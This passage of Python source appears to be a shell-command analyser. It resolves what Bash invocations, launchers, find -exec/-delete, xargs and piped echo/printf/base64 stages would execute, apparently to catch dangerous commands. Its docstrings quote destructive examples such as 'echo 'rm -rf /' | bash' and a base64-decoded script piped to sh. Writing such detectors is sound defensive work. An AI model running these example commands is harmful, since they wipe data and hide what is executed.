    head = [_restore_hybrid_word(word, literals) for word in arguments[start:]]
    invocation = [*head, *tail[consumed:]]
    invoked, _, failed = _unwrap_invocation(invocation, _shell_builtin(invocation))
    if (
        failed
        or not invoked
        or (
            posixpath.basename(invoked[0]).lower() not in _SHELLS
            and "<" not in invoked[0]
            and ">" not in invoked[0]
        )
    ):
        return 0, []
    argv: list[str] = []
    redirects: list[str] = []
    while _shell_argv_script_index([*head, *argv]) is None:
        if consumed == len(tail):
            return 0, []
        item = tail[consumed]
        if _shell_argv_script_index([*head, *argv, item]) is not None:
            script_text, consumed = _complete_script_operand(item, tail, consumed + 1)
            argv.append(script_text)
            break
        end = _argv_redirect(tail, consumed, redirects)
        if end == consumed:
            argv.append(item)
            end += 1
        consumed = end
    if shell_argv and not (
        split == 0 and consumed < len(tail) and _packed_redirect_command(tail[consumed])
    ):
        argv.extend(tail[consumed:])
        consumed = len(tail)
    while consumed < len(tail):
        end = _argv_redirect(tail, consumed, redirects)
        if end == consumed:
            break
        consumed = end
    if redirects:
        fragments.append(_argv_shell_text(redirects))
    if argv:
        fragments.append(_join_shell_argv(argv))
    return consumed, fragments


def _recognize_command_run(
    entries: list[tuple[int, str]],
) -> Iterator[tuple[int, str | list[str]]]:
    # A list whose first word is the operator is a syntax error. Bash runs
    # nothing after it, including later argv elements.
    if entries and _exact_argv_operator(entries[0][1]):
        return
    if len(entries) > 1:
        split_line = any(_continues_shell_line(value) for _, value in entries[:-1])
        if split_line:
            entries = list(_join_split_groups(entries))
        if split_line or any(
            "\\\n" in value or "\\\r\n" in value for _, value in entries
        ):
            entries = list(_split_continued_redirects(entries))
    guarded = any("&&" in value or "||" in value for _, value in entries)
    if guarded or any(_ASSIGN_PREFIX.match(value.lstrip()) for _, value in entries):
        entries = list(_shell_launcher_entries(entries, guarded=guarded))
    # Attach a leading guard only after the preceding command has its argv
    # and redirects. Its last entry may be a target or an operand.
    previous: str | list[str] | None = None
    previous_position = 0
    for position, item in _command_run_groups(entries):
        fragment = _without_leading_shell_noops(item) if isinstance(item, str) else ""
        if isinstance(item, str) and not fragment:
            continue
        if previous is not None:
            if (
                isinstance(previous, str)
                and isinstance(item, str)
                and _continued_redirect_word(previous)
            ):
                previous += "\n" + fragment
                continue
            if (
                isinstance(item, str)
                and _leading_list_operator(item)
                and fragment.lstrip(" \t\r").startswith(("&&", "||"))
            ):
                text = (
                    _argv_shell_text(previous)
                    if isinstance(previous, list)
                    else previous
                )
                previous = _append_shell_fragment(text, fragment)
                continue
            if isinstance(previous, str) and _ends_with_guard(previous):
                text = _argv_shell_text(item) if isinstance(item, list) else item
                previous += "\n" + text
                continue
            if (
                isinstance(previous, str)
                and isinstance(item, str)
                and _can_take_trailing_redirect(previous)
                and _opens_with_redirect(fragment)
            ):
                previous = _append_shell_fragment(previous, fragment)
                continue
            if (
                isinstance(previous, str)
                and isinstance(item, str)
                and fragment
                and _ends_with_redirect_operator(previous)
            ):
                previous = _append_shell_fragment(previous, fragment)
                continue
            yield previous_position, previous
        previous_position, previous = position, item
    if previous is not None:
        yield previous_position, previous


def _command_inputs(step: Step) -> Iterator[str | list[str]]:
    """Yield each command as shell text or argv."""
    fields = list(_command_fields(step))
    active = [False] * sum(map(len, fields))
    for entries in fields:
        for position, value in entries:
            active[position] = bool(_without_leading_shell_noops(value))
    commands_before = list(accumulate(active, initial=0))
    commands = (
        command
        for entries in fields
        for run in _command_runs(entries, commands_before)
        for command in _recognize_command_run(run)
    )
    for _, command in sorted(commands, key=lambda item: item[0]):
        yield command


@dataclass(frozen=True)
class _ShellStartup:
    operand: int
    command: bool
    stdin: bool
    runs: bool
    failed: bool
    settings: dict[str, bool]

    @property
    def parse_only(self) -> bool:
        return not self.failed and (
            self.settings.get("noexec", False)
            or self.settings.get("dump_strings", False)
        )


def _shell_startup(invoked: list[str]) -> _ShellStartup:
    """Locate the script and determine whether startup executes it."""
    settings: dict[str, bool] = {}
    strict = posixpath.basename(invoked[0]).lower() == "bash"
    saw_short = False
    index = len(invoked)
    entries = iter(enumerate(invoked[1:], 1))
    for position, option in entries:
        if option in _SHELL_OPTION_END:
            index = position + 1
            break
        if not option.startswith(("-", "+")) or option == "+":
            index = position
            break
        if strict and saw_short and option.startswith("--"):
            return _ShellStartup(position + 1, False, False, False, True, settings)
        if option in _INFORMATION_OPTIONS:
            return _ShellStartup(position + 1, False, False, False, False, {})
        if option in {"--dump-strings", "--dump-po-strings"}:
            settings["dump_strings"] = True
        if option in _SHELL_LONG_OPTIONS_WITH_VALUE:
            valid = next(entries, None) is not None
        elif option in _BASH_LONG_OPTIONS:
            valid = True
        else:
            saw_short = True
            valid = _apply_bash_flags(
                option, (value for _, value in entries), settings, startup=True
            )
        if not valid and strict:
            return _ShellStartup(position + 1, False, False, False, True, settings)
    command = settings.get("command", False)
    failed = command and index >= len(invoked)
    return _ShellStartup(
        index,
        command,
        settings.get("stdin", False),
        not (
            failed
            or settings.get("noexec", False)
            or settings.get("dump_strings", False)
        ),
        failed,
        settings,
    )


def _shell_c_operand(invoked: list[str]) -> int | None:
    if not _is_shell(invoked):
        return None
    startup = _shell_startup(invoked)
    if startup.command and startup.operand < len(invoked):
        return startup.operand
    return None


def _is_shell(words: list[str]) -> bool:
    return bool(words) and posixpath.basename(words[0]).lower() in _SHELLS


def _peel_exec(words: list[str]) -> list[str] | None:
    """Return the external target of a real exec builtin, or its empty argv."""
    arguments = [words[i] for i in _argument_indexes(words, {})]
    parsed = _wrapper_options(arguments, {"-a": True, "-c": False, "-l": False})
    return None if parsed is None else arguments[parsed[0] :]


def _exec_replaces_shell(builtin: list[str], dirs: _Dirs) -> bool:
    if builtin[:1] != ["exec"]:
        return False
    child = _peel_exec(builtin)
    return bool(
        child
        and (
            "execfail" not in dirs.shopt_options
            or _lookup_without_functions(child[0], dirs, dirs.cwd, external=True)
        )
    )


def _unwrap_invocation(
    words: list[str], builtin: list[str], launch: _Launch | None = None
) -> tuple[list[str], str, bool]:
    """Find the executed command, including an external target of exec."""
    if builtin[:1] == ["exec"]:
        child = _peel_exec(builtin)
        if child is None:
            return [], "", True
        return _unwrap_command(child, peel_builtins=False, launch=launch)
    return _unwrap_command(words, require_builtin=True, launch=launch)


def _shell_script_fd(invoked: list[str], launch: _Launch | None = None) -> str | None:
    """Descriptor a shell reads its script from, after the wrappers Bash runs.

    ``exec`` is the shell builtin only when this shell invokes it (including
    behind ``command`` or ``builtin``). An ``exec`` found by peeling ``nice``,
    ``stdbuf``, ``env``, or ``sudo`` is an external program those tools cannot
    find, so the here-document is not a script. After a real ``exec``, the
    next word is looked up as an external program: ``command`` is not one.
    """
    invoked, _, failed = _unwrap_invocation(invoked, _shell_builtin(invoked), launch)
    if failed or not invoked or posixpath.basename(invoked[0]).lower() not in _SHELLS:
        return None
    invoked = [invoked[i] for i in _argument_indexes(invoked, {})]
    startup = _shell_startup(invoked)
    if not startup.runs:
        return None
    return _startup_input_fd(invoked, startup)


def _startup_input_fd(invoked: list[str], startup: _ShellStartup) -> str | None:
    if startup.command:
        return None
    index = startup.operand
    if startup.stdin or index == len(invoked) or invoked[index] == "/dev/stdin":
        return "0"
    return _descriptor_path(invoked[index])


def _shell_argv_script_index(argv: list[str]) -> int | None:
    """Locate the shell script in argv, including any launcher prefix."""
    indexed: list[str] = [_ArgvWord(word, index) for index, word in enumerate(argv)]
    invoked, _, failed = _unwrap_invocation(indexed, _shell_builtin(indexed))
    if failed:
        return None
    script = _shell_c_operand(invoked)
    word = invoked[script] if script is not None else None
    return word.argv_index if isinstance(word, _ArgvWord) else None


def _find_execs(words: list[str]) -> list[list[str]]:
    """Resolve literal find predicates before substituting the exec target."""
    paths: list[str] = []
    name = ""
    path = ""
    reachable = True
    found: list[list[str]] = []

    def visited_target() -> str:
        if paths and path and not any(char in path for char in "*?["):
            candidate = posixpath.normpath(path)
            if any(
                candidate == (root := posixpath.normpath(base))
                or candidate.startswith(root.rstrip("/") + "/")
                or (root == "." and not candidate.startswith(("/", "../")))
                for base in paths
            ):
                return path
        elif paths and name and not any(char in name for char in "*?["):
            base = paths[0]
            return name if name.startswith("/") else posixpath.join(base, name)
        elif len(paths) == 1:
            return paths[0]
        return ""

    index = 0
    while index < len(words):
        word = words[index]
        if word in {
            "-name",
            "-iname",
            "-path",
            "-ipath",
            "-wholename",
        } and index + 1 < len(words):
            if word in {"-name", "-iname"}:
                name = words[index + 1]
            else:
                path = words[index + 1]
            index += 2
            continue
        if word == "-false":
            reachable = False
        elif word in {"-o", "-or", ","}:
            reachable, name, path = True, "", ""
        elif word in {"-maxdepth", "-mindepth", "-type"}:
            index += 2
            continue
        if word in {"-exec", "-execdir", "-ok"}:
            index += 1
            command: list[str] = []
            while index < len(words) and words[index] not in {";", "+", "\\;"}:
                command.append(words[index])
                index += 1
            if index < len(words):
                index += 1
            target = visited_target()
            if reachable and command and target:
                found.append([target if part == "{}" else part for part in command])
            continue
        if word == "-delete":
            # -delete unlinks every visited name, depth first, like rm -r -f.
            target = visited_target()
            if reachable and target:
                found.append(["rm", "-r", "-f", "--", target])
            index += 1
            continue
        if word.startswith("-"):
            index += 1
            continue
        paths.append(word)
        index += 1
    return found


_SSH_VALUES = {
    "-b",
    "-c",
    "-D",
    "-E",
    "-F",
    "-i",
    "-J",
    "-L",
    "-l",
    "-o",
    "-p",
    "-R",
    "-S",
    "-W",
    "-w",
}


def _ssh_remote(words: list[str]) -> list[str]:
    index = 0
    while index < len(words):
        word = words[index]
        if word == "--":
            index += 1
            break
        if word.startswith("-"):
            name = word.split("=", 1)[0]
            index += 2 if name in _SSH_VALUES and "=" not in word else 1
            continue
        break
    if index >= len(words):
        return []
    return words[index + 1 :]


def _xargs_command(producer: list[str], consumer: list[str]) -> list[str]:
    prod = unwrap_command(producer)
    cons = unwrap_command(consumer)
    if (
        not prod
        or not cons
        or posixpath.basename(cons[0]).lower() != "xargs"
        or posixpath.basename(prod[0]).lower() not in {"echo", "printf"}
    ):
        return []
    inputs: list[str] = []
    for option, value in command_arguments(prod[1:], set()):
        if option or not value or value.startswith("-"):
            continue
        if (
            not inputs
            and posixpath.basename(prod[0]).lower() == "printf"
            and "%" in value
        ):
            continue
        inputs.append(value)
    valued = {"-I", "-i", "-J", "-L", "-n", "-P", "-a", "-d", "-s"}
    index = 1
    while index < len(cons):
        word = cons[index]
        if word in valued:
            index += 2
            continue
        if word.startswith("-"):
            index += 1
            continue
        break
    command = cons[index:]
    if not command or not inputs:
        return []
    if "{}" in command:
        return [inputs[0] if part == "{}" else part for part in command]
    return [*command, *inputs]


def _literal_output(invoked: list[str]) -> str | None:
    """Text a literal ``printf`` or ``echo`` writes to stdout, if known."""
    if not invoked:
        return None
    program = posixpath.basename(invoked[0]).lower()
    if program == "printf" and len(invoked) >= 2:
        return _apply_printf(_decode_printf_escapes(invoked[1]), invoked[2:])
    if program == "echo":
        # Bash echo reads only leading -n/-e/-E words as options, so the
        # ``-rf`` in ``echo rm -rf /`` is printed.
        args = invoked[1:]
        newline = True
        escapes = False
        while args and re.fullmatch(r"-[neE]+", args[0]):
            newline = newline and "n" not in args[0]
            for flag in args[0][1:]:
                escapes = flag == "e" if flag in "eE" else escapes
            args = args[1:]
        text = " ".join(args)
        if escapes:
            text = _decode_printf_escapes(text)
        return text + ("\n" if newline else "")
    return None


def _decoded_stage(invoked: list[str], text: str) -> str | None:
    """Output of ``base64 -d`` or ``openssl base64 -d`` given ``text`` on stdin."""
    program = posixpath.basename(invoked[0]).lower()
    words = invoked[1:]
    if program == "openssl" and words[:1] in (["base64"], ["enc"]):
        words = words[1:]
        if invoked[1] == "enc" and not {"-base64", "-a"} & set(words):
            return None
        if "-in" in words or "-d" not in words:
            return None
    elif program == "base64":
        if any(not word.startswith("-") for word in words):
            # A file operand replaces stdin.
            return None
        if not any(
            word == "--decode" or re.fullmatch(r"-[a-z]*d[a-z]*", word)
            for word in words
        ):
            return None
    else:
        return None
    try:
        return base64.b64decode("".join(text.split()), validate=True).decode()
    except (ValueError, UnicodeDecodeError):
        return None


def _piped_script(produced: list[list[str]]) -> str | None:
    """Script text a literal ``echo``/``printf`` pipes into a shell's stdin.

    ``echo 'rm -rf /' | bash`` and ``echo cm0g... | base64 -d | sh`` run the
    text as shell code. Only literal producers and base64 decoders count.
    """
    invoked = [unwrap_command(stage) for stage in produced]
    if len(invoked) < 2 or not all(invoked):
        return None
    shell = invoked[-1]
    if posixpath.basename(shell[0]).lower() not in _SHELLS:
        return None
    shell_args = [shell[i] for i in _argument_indexes(shell, {})]
    startup = _shell_startup(shell_args)
    if not startup.runs or _startup_input_fd(shell_args, startup) != "0":
        return None
    if any(
        option in {"<", "<<", "<<<", "<>"} and _uses_descriptor(option, "0")
        for option, _ in command_arguments(shell[1:], set())
    ):
        return None
    stages = invoked[1:-1]
    text = _literal_output(invoked[0])
    if text is None:
        # ``base64 -d <<< cm0g... | sh``: a decoder whose stdin is a here-string.
        text, first = _herestring_stdin(invoked[0])
        stages = [first, *stages]
    for stage in stages:
        if text is None:
            return None
        text = _decoded_stage(stage, text)
    return text


def _herestring_stdin(words: list[str]) -> tuple[str | None, list[str]]:
    """Here-string text a command reads on stdin, and its words without redirects."""
    text: str | None = None
    plain: list[str] = []
    index = 0
    while index < len(words):
        word = words[index]
        if _is_redirect(word, {}) and index + 1 < len(words):
            if _uses_descriptor(word, "0") and word in {"<", "<<", "<<<", "<>"}:
                text = words[index + 1] + "\n" if word == "<<<" else None
            index += 2
            continue
        plain.append(word)
        index += 1
    return text, plain


def _note_generated_file(words: list[str], cwd: str) -> None:
    """``printf`` / ``echo`` redirected onto a file leaves that text for later tools."""
    invoked = unwrap_command(words)
    text = _literal_output(invoked)
    if text is None:
        return
    for option, value in command_arguments(invoked[1:], set()):
        if (
            _redirects_stdout(option)
            and value
            and value not in {"/dev/null", "/dev/zero"}
        ):
            remember_file(_resolve_path(value, cwd), text)


# Launchers that run another program: options that take a separate value,
# leading operands before the command, and options whose value is shell text.
_LAUNCHERS: dict[str, tuple[frozenset[str], int, frozenset[str]]] = {
    "su": (
        frozenset({"-g", "-G", "-s", "-w", "--group", "--supp-group", "--shell"}),
        -1,
        frozenset({"-c", "--command", "--session-command"}),
    ),
    "runuser": (
        frozenset(
            {"-u", "-g", "-G", "-s", "-w", "--user", "--group", "--supp-group"}
            | {"--shell", "--whitelist-environment"}
        ),
        0,
        frozenset({"-c", "--command", "--session-command"}),
    ),
    "sg": (frozenset(), 1, frozenset({"-c"})),
    "flock": (
        frozenset({"-w", "-E", "--timeout", "--wait", "--conflict-exit-code"}),
        1,
        frozenset({"-c", "--command"}),
    ),
    "script": (
        frozenset({"-t", "-T", "-I", "-O", "-B", "-E", "-m", "--timing"})
        | frozenset(
            {"--log-in", "--log-out", "--log-io", "--echo", "--logging-format"}
        ),
        -1,
        frozenset({"-c", "--command"}),
    ),
    "chroot": (frozenset({"--userspec", "--groups"}), 1, frozenset()),
    "doas": (frozenset({"-u", "-C"}), 0, frozenset()),
    "pkexec": (frozenset({"--user"}), 0, frozenset()),
    "strace": (
        frozenset({"-o", "-e", "-p", "-s", "-u", "-E", "-a", "-b", "-I", "-O", "-S"})
        | frozenset({"-P", "-X"}),
        0,
        frozenset(),
    ),
    "ltrace": (frozenset({"-o", "-e", "-p", "-s", "-u", "-a", "-n"}), 0, frozenset()),
    "setarch": (frozenset(), 1, frozenset()),
    "linux32": (frozenset(), 0, frozenset()),
    "linux64": (frozenset(), 0, frozenset()),
    "unshare": (
        frozenset({"-S", "-G", "-R", "-w", "--setuid", "--setgid", "--root", "--wd"})
        | frozenset({"--map-user", "--map-group", "--propagation", "--setgroups"}),
        0,
        frozenset(),
    ),
    "nsenter": (
        frozenset({"-t", "-S", "-G", "--target", "--setuid", "--setgid"}),
        0,
        frozenset(),
    ),
    "prlimit": (frozenset({"-p", "--pid"}), 0, frozenset()),
    "eatmydata": (frozenset(), 0, frozenset()),
    "chrt": (frozenset(), 1, frozenset()),
    "watch": (
        frozenset({"-n", "-d", "-q", "--interval", "--differences", "--equexit"}),
        0,
        frozenset(),
    ),
}


def _launched_command(invoked: list[str]) -> tuple[str, list[str]] | None:
    """What a launcher such as ``su -c`` or ``chroot / cmd`` runs.

    Returns ``("text", [script])`` for a ``-c`` shell string and
    ``("argv", words)`` for a command operand. ``su`` and ``script`` take no
    command operand, only ``-c``.
    """
    if not invoked:
        return None
    program = posixpath.basename(invoked[0]).lower()
    if program not in _LAUNCHERS:
        return None
    valued, operands, text_options = _LAUNCHERS[program]
    words = [invoked[i] for i in _argument_indexes(invoked, {})][1:]
    if program in {"su", "runuser", "script", "sg"}:
        # GNU getopt permutes: ``su root -c CMD`` still takes ``-c``.
        for index, word in enumerate(words):
            if word == "--":
                break
            if word in text_options and index + 1 < len(words):
                return "text", [words[index + 1]]
            name, equals, value = word.partition("=")
            if equals and name in text_options and value:
                return "text", [value]
    index = 0
    while index < len(words):
        word = words[index]
        if word == "--":
            index += 1
            break
        if not word.startswith("-") or word == "-":
            break
        name, equals, value = word.partition("=")
        if name in text_options:
            if equals:
                return ("text", [value]) if value else None
            return ("text", [words[index + 1]]) if index + 1 < len(words) else None
        short = name[:2] if not name.startswith("--") else name
        if short in text_options and len(name) > 2:
            # ``-cCMD`` glues the shell text to the option.
            return "text", [word[2:]]
        index += 2 if name in valued and not equals else 1
    if operands < 0:
        return None
    command = words[index + operands :]
    if not command:
        return None
    if command[0] in text_options or command[0].startswith(tuple(text_options)):
        # ``flock FILE -c CMD`` puts the shell text after the lock file.
        return _launched_command([invoked[0], *command])
    if program == "watch":
        # Without ``-x``, watch hands the words to ``sh -c``.
        return "text", [" ".join(command)]
    return "argv", command


def _descriptor_script(descriptors: _InputRoutes, fd: str | None) -> str:
    """Remaining here-string text on ``fd``, which the reader consumes."""
    route = descriptors.get(fd) if fd is not None else None
    if not isinstance(route, _InputSource) or not route.body:
        return ""
    if route.replacement_script is not None:
        return ""
    body, route.body = route.body, ""
    return body


def _literal_pipeline_output(body: str, dirs: "_Dirs") -> str:
    """Output of a literal ``printf``/``echo`` pipeline, optionally base64-decoded."""
    tokens, literals = _execution_tokens(
        body, group_braces=True, capture_substitutions=True
    )
    stages: list[list[str]] = [[]]
    for token in _separate_control_tokens(tokens):
        if token == "|":
            stages.append([])
        elif token in _LIST_END | _PIPES | {"(", ")"} or isinstance(
            literals.get(token), _ShellExpansion
        ):
            return ""
        else:
            stages[-1].append(token)
    produced = [_restore_words(stage, literals, dirs) for stage in stages if stage]
    if len(produced) != len(stages):
        return ""
    return _piped_script([*produced, ["sh"]]) or ""


def _process_substitution_script(
    words: list[str],
    shell_args: list[str],
    startup: _ShellStartup,
    source: tuple[list[str], dict[str, str]],
    dirs: "_Dirs",
) -> str:
    """Script a shell reads from a literal process substitution.

    ``bash <(printf 'cmd')`` and ``bash -s < <(printf 'cmd')`` run the
    producer's output, like ``printf 'cmd' | bash``.
    """
    tokens, literals = source
    bodies = [
        literal.body
        for token in _move_leading_redirects(tokens, literals)
        if isinstance(literal := literals.get(token), _ShellSubstitution)
        and literal == "__procsub__"
    ]
    positions = [index for index, word in enumerate(words) if word == "__procsub__"]
    if not bodies or len(bodies) != len(positions):
        return ""
    fd = _startup_input_fd(shell_args, startup)
    chosen: int | None = None
    if fd is None and startup.operand < len(shell_args):
        operand = shell_args[startup.operand]
        chosen = next(
            (order for order, index in enumerate(positions) if words[index] is operand),
            None,
        )
    elif fd is not None:
        # The last input redirect of the shell's script descriptor wins.
        last = None
        for index, option in enumerate(words[:-1]):
            if (
                option in {"<", "<<", "<<<", "<>"}
                and _is_redirect(option, {})
                and _uses_descriptor(option, fd)
            ):
                last = index + 1
        if last in positions and words[last - 1] in {"<", "<>"}:
            chosen = positions.index(last)
    if chosen is None:
        return ""
    return _literal_pipeline_output(bodies[chosen], dirs)


def _sourced_script(builtin: list[str], descriptors: _InputRoutes, cwd: str) -> str:
    """Text ``source FILE`` / ``. FILE`` runs: a known file or here-string."""
    operands = [builtin[i] for i in _argument_indexes(builtin, {})][1:]
    if operands[:1] == ["--"]:
        operands = operands[1:]
    if not operands:
        return ""
    fd = _descriptor_path(operands[0])
    if fd is not None:
        return _descriptor_script(descriptors, fd)
    return _scope_file(_resolve_path(operands[0], cwd))


def _script_file(args: list[str], startup: _ShellStartup, cwd: str) -> str:
    if startup.operand < len(args):
        return _scope_file(_resolve_path(args[startup.operand], cwd))
    return ""


def _shell_startup_status(
    args: list[str],
    startup: _ShellStartup,
    cwd: str,
    descriptors: _InputRoutes,
    bodies: dict[int, _InputSource] | None = None,
) -> bool:
    if not startup.parse_only:
        return not startup.failed
    if startup.command:
        return _shell_syntax_ok(args[startup.operand])
    if (fd := _startup_input_fd(args, startup)) is not None:
        route = descriptors.get(fd)
        if isinstance(route, int) and bodies is not None:
            route = bodies.get(route)
        if isinstance(route, _InputSource) and route.body is not None:
            return _shell_syntax_ok(route.body)
        return True
    return _shell_syntax_ok(_script_file(args, startup, cwd))


def _separate_control_tokens(
    tokens: list[str], *, track_adjacency: bool = False
) -> list[str]:
    """Split adjacent shell separators and consume operator continuations."""
    separated: list[str] = []
    for token in tokens:
        parts = [token]
        if (
            len(token) > 1
            and all(char in _SHELL_PUNCTUATION for char in token)
            and ("\n" in token or re.search(r"\)[();&|<>]|[;&|][()]", token))
        ):
            parts = re.findall(
                r";;&|;;|;&|&&|\|\||\|&|&>>?|<<<|<<|<>|<&|>>|>\||>&|[();&|<>\n]", token
            )
        for offset, part in enumerate(parts):
            if part == "\n" and separated and separated[-1] in _PIPES | {"&&", "||"}:
                continue
            if track_adjacency:
                joined = (
                    parts[offset - 1] != "\n"
                    if offset
                    else isinstance(token, _JoinedSyntaxToken)
                )
                if joined:
                    part = _JoinedSyntaxToken(part)
            separated.append(part)
    return separated


def _shell_syntax_ok(value: str, depth: int = 0) -> bool:
    """Check the syntax of known parse-only input without running commands."""
    if depth >= _NESTED_SHELL_DEPTH:
        return True
    try:
        source = _expand_ansi_c(_strip_heredoc_bodies(value, syntax_only=True))
        protected, literals = _protect_shell_literals(
            source, group_braces=True, capture_substitutions=True, syntax_only=True
        )
        words = _lex_shell(protected, track_adjacency=True)
        if words is None:
            return False
        tokens = _separate_control_tokens(words, track_adjacency=True)
        braces = {
            brace: token
            for token, brace in literals.items()
            if token.endswith(("brace{\0", "brace}\0"))
        }
        _, after = _parse_list(tokens, 0, braces, literals, strict=True)
        return after == len(tokens) and _expansion_syntax_ok(literals, depth)
    except _InvalidShellSyntax:
        return False


def _expansion_syntax_ok(literals: dict[str, str], depth: int) -> bool:
    if depth >= _NESTED_SHELL_DEPTH:
        return True
    for expansion in literals.values():
        if isinstance(expansion, _ShellSubstitution):
            if not _shell_syntax_ok(expansion.body, depth + 1):
                return False
        elif isinstance(expansion, _SyntaxParameter):
            _, nested = _protect_shell_literals(
                expansion.source[2:-1],
                capture_substitutions=True,
                syntax_only=True,
                parameter_quote=expansion.quote,
            )
            if not _expansion_syntax_ok(nested, depth + 1):
                return False
        elif isinstance(expansion, _ArithmeticExpansion | _ArithmeticExpression):
            inner = (
                expansion.source[3:-2]
                if isinstance(expansion, _ArithmeticExpansion)
                else expansion
            )
            _, nested = _protect_shell_literals(
                inner, capture_substitutions=True, syntax_only=True, parameter_quote=""
            )
            if not _expansion_syntax_ok(nested, depth + 1):
                return False
    return True


def _run_text(
    value: str,
    dirs: _Dirs,
    depth: int,
    out: list[tuple[list[str], str]],
    *,
    bind: bool,
    persist_dir: bool,
) -> bool:
    if depth > _NESTED_SHELL_DEPTH or not value:
        return True
    # A single folded substitution already has the default success status.
    folded: dict[str, str] | None = (
        {} if value.count("$(") + value.count("`") // 2 > 1 else None
    )
    expanded = _textual_expansions(value, dirs, depth, folded_statuses=folded)
    tokens, literals = _execution_tokens(
        expanded,
        group_braces=True,
        capture_substitutions=True,
    )
    if folded:
        literals.update(folded)
    literals.update(dirs.heredoc_literals)
    braces = {
        literal: token for token, literal in literals.items() if literal in {"{", "}"}
    }
    items, _index = _parse_list(_separate_control_tokens(tokens), 0, braces, literals)
    split_names = dirs.split_names
    dirs.split_names = _unquoted_expansion_names(expanded)
    try:
        return _run_list(
            items, dirs, depth, out, literals, persist_dir=persist_dir, bind=bind
        )
    finally:
        dirs.split_names = split_names


def _run_list(
    items: list[tuple[str, _Pipeline]],
    dirs: _Dirs,
    depth: int,
    out: list[tuple[list[str], str]],
    literals: dict[str, str],
    *,
    persist_dir: bool,
    bind: bool,
    executed: list[_Piece] | None = None,
    tested: bool = False,
) -> bool:
    ok = dirs.status
    if dirs.exit_status is not None:
        return dirs.exit_status
    if dirs.noexec:
        return ok
    start = 0
    for end, (separator, _) in enumerate(items):
        if separator in {"&&", "||"} and end + 1 < len(items):
            continue
        # A trailing ampersand scopes the entire preceding AND-OR list.
        background = separator == "&"
        list_dirs = _copy_dirs(dirs) if background else dirs
        prev = ";"
        for term, pipeline in items[start : end + 1]:
            if (prev != "&&" or ok) and (prev != "||" or not ok):
                inherited = list_dirs.ignore_errexit
                guarded = tested or term in {"&&", "||"} or pipeline.negated
                list_dirs.ignore_errexit = inherited or guarded
                try:
                    ok = _run_pipeline(
                        pipeline,
                        list_dirs,
                        depth,
                        out,
                        literals,
                        persist_dir=persist_dir,
                        bind=bind,
                        executed=executed,
                        background=background,
                    )
                finally:
                    list_dirs.ignore_errexit = inherited
                list_dirs.status = ok
                if not ok and list_dirs.errexit and not (inherited or guarded):
                    list_dirs.exit_status = False
                if list_dirs.exit_status is not None:
                    if not background:
                        return list_dirs.exit_status
                    break
                if list_dirs.noexec:
                    if not background:
                        return ok
                    break
            prev = term
        if background:
            # The enclosing shell gets the status of launching the list.
            dirs.status = ok = True
        start = end + 1
    return ok


def _literal_group_noops(
    stages: list[_Piece],
    commands: list[tuple[list[str], str]],
    literals: dict[str, str],
    known: _Assignments,
) -> bool:
    if (
        commands
        and len(commands) == len(stages)
        and all(piece.kind == "cmd" for piece in stages)
    ):
        # The implicit 2>&1 added for |& does not open a file.
        return all(
            _literal_noop(
                words[:-2] if piece.pipe_stderr else words,
                _move_leading_redirects(piece.words, literals),
                literals,
                known,
            )
            for (words, _), piece in zip(commands, stages, strict=True)
        )
    return len(commands) == 1 and _literal_noop(commands[0][0], [], literals, known)


def _literal_noop(
    body: list[str], tokens: list[str], literals: dict[str, str], known: _Assignments
) -> bool:
    if body[:1] in (["command"], ["builtin"]):
        body = unwrap_command(body)
    if body[:1] != [":"]:
        return False
    operands = body[1:]
    if operands and tokens:
        operands = [_expand_names(word, known) for word in tokens[-len(operands) :]]
    remaining = iter(operands)
    for word in remaining:
        operator = literals.get(word, word)
        if operator == ">&" and isinstance(operator, _DescriptorRedirect):
            descriptor = next(remaining, "")
            if descriptor.isascii() and descriptor.isdecimal():
                continue
            return False
        if _is_redirect(word, literals) or "__procsub__" in word:
            return False
        # Protected text was literal before quote removal.
        if "\0literal" in word:
            for marker, literal in literals.items():
                if not isinstance(literal, _ShellExpansion):
                    word = word.replace(marker, "")
        if not _NON_LITERAL.isdisjoint(word):
            return False
    return True


def _run_substitutions(
    words: list[str],
    literals: dict[str, str],
    dirs: _Dirs,
    depth: int,
    out: list[tuple[list[str], str]],
    *,
    commandless: bool = False,
) -> bool:
    """Record expansion evidence and return the last command substitution status."""
    status = True
    if depth >= _NESTED_SHELL_DEPTH:
        return status
    substitutions = _word_substitutions(
        words, literals, dirs.assignments, include_folded=True
    )
    if commandless:
        substitutions = _assignment_substitutions(words, literals, dirs.assignments)
    for substitution in substitutions:
        if isinstance(substitution, _FoldedSubstitution):
            status = True
            continue
        child = _copy_dirs(dirs)
        command = substitution.source.startswith(("$(", "`"))
        if command:
            child.errexit = False
        body = substitution.body
        # Static printf folding already removed these escapes. The execution
        # body kept them, so ``\$name`` and a nested backtick never ran.
        if substitution.source.startswith("`"):
            body = _unescape_backtick(body)
        result = _run_text(
            body,
            child,
            depth + 1,
            out,
            bind=True,
            persist_dir=True,
        )
        if command:
            status = result
    return status


def _assignment_substitutions(
    words: list[str], literals: dict[str, str], assignments: _Assignments
) -> Iterator[_ShellSubstitution]:
    """Assignment expansions precede redirections of a commandless command."""
    known = dict(assignments)
    redirects: list[str] = []
    tokens = iter(words)
    for word in tokens:
        if _is_redirect(word, literals):
            if (target := next(tokens, None)) is not None:
                redirects.append(target)
        else:
            yield from _word_substitutions([word], literals, known, include_folded=True)
            _absorb_words([word], known, literals)
    yield from _word_substitutions(redirects, literals, known, include_folded=True)


_ARITHMETIC_TOKEN = re.compile(
    r"\s*(?:([0-9][a-zA-Z0-9_@#]*)"
    r"|(\$\{[a-zA-Z_][a-zA-Z0-9_]*\}|\$?[a-zA-Z_][a-zA-Z0-9_]*)"
    r"|(<<=|>>=|[+*/%&^|-]=|\+\+|--|\*\*|&&|\|\||<<|>>|<=|>=|==|!="
    r"|[!~+*/%<>&^|()\[\],:=?-]))"
)
_ARITHMETIC_UNARY: dict[str, Callable[[int], int]] = {
    "+": operator.pos,
    "-": operator.neg,
    "!": operator.not_,
    "~": operator.invert,
}
_ARITHMETIC_BINARY: dict[str, tuple[int, Callable[[int, int], int]]] = {
    "||": (4, lambda lhs, rhs: bool(lhs or rhs)),
    "&&": (5, lambda lhs, rhs: bool(lhs and rhs)),
    "|": (6, operator.or_),
    "^": (7, operator.xor),
    "&": (8, operator.and_),
    "==": (9, operator.eq),
    "!=": (9, operator.ne),
    "<": (10, operator.lt),
    "<=": (10, operator.le),
    ">": (10, operator.gt),
    ">=": (10, operator.ge),
    "<<": (11, lambda lhs, rhs: lhs << (rhs & 63)),
    ">>": (11, lambda lhs, rhs: lhs >> (rhs & 63)),
    "+": (12, operator.add),
    "-": (12, operator.sub),
    "*": (13, operator.mul),
